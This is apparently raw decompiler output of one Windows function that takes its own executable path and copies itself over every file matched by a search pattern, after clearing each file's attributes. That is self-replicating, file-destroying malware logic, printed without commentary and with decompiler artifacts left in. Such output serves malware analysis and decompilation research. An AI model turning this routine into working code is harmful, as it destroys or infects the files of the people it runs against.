extern char g_522128;
extern char g_5851ea;

int VM_1()
{
    char v0;  // [bp-0x35c]
    char v1;  // [bp-0x330]
    char v2;  // [bp-0x10c]
    unsigned int v3;  // [bp-0x8]
    char v4;  // [bp-0x4]
    unsigned int v6;  // eax
    unsigned int v7;  // eax
    unsigned int v8;  // eax

    v3 = 698072773 ^ &v4;
    GetModuleFileNameW(NULL, &v2, 0x100);
    v6 = FindFirstFileW(&g_522128, &v0);
    g_5851ea = v6;
    if ((((char)[D] x86g_calculate_eflags_all(0x6<32>, Load(addr=0x5851ea<32>, size=4, endness=Iend_LE), 0xffffffff<32>, 0x0<32>) | 2) & 64))
    {
        security_check_cookie(v3 ^ &v4);
        return 1;
    }
    SetFileAttributesW(&v1, 128);
    while (true)
    {
        CopyFileW(&v2, &v1, 0);
        v7 = FindNextFileW(g_5851ea, &v0);
        if (((char)[D] x86g_calculate_eflags_all(0xf<32>, eax<4>, 0x0<32>, 0x0<32>) & 64))
            break;
        SetFileAttributesW(&v1, 128);
    }
    v8 = security_check_cookie(v3 ^ &v4);
    return v8;
}
